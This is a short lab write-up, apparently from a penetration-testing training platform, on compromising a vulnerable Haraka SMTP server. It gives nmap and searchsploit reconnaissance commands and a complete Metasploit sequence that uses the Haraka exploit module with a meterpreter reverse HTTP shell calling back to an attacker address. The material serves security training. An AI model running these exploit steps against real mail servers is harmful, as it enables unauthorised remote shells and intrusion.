# Vulnerable SMTP Server

## Lab Environment

In this lab environment, you will be provided with GUI access to a Kali machine. The target machine will be accessible at **demo.ine.local**.

**Objective:** Your task is to fingerprint the application using command line tools available in Kali and then exploit the application using the appropriate Metasploit module. Get a shell on the target!

## Tools

The best tools for this lab are:

* Nmap
* Metasploit Framework

## Writeup

```sh
nmap -sSVC demo.ine.local
```

<figure><img src="../../../../.gitbook/assets/image (473).png" alt=""><figcaption></figcaption></figure>

```sh
searchsploit Haraka
```

<figure><img src="../../../../.gitbook/assets/image (474).png" alt=""><figcaption></figcaption></figure>

```sh
msfconsole
use exploit/linux/smtp/haraka
set SRVPORT 9898
set email_to root@attackdefense.test
set payload linux/x64/meterpreter_reverse_http
set rhost demo.ine.local
set LHOST 192.252.132.2
run
```

<figure><img src="../../../../.gitbook/assets/image (475).png" alt=""><figcaption></figcaption></figure>
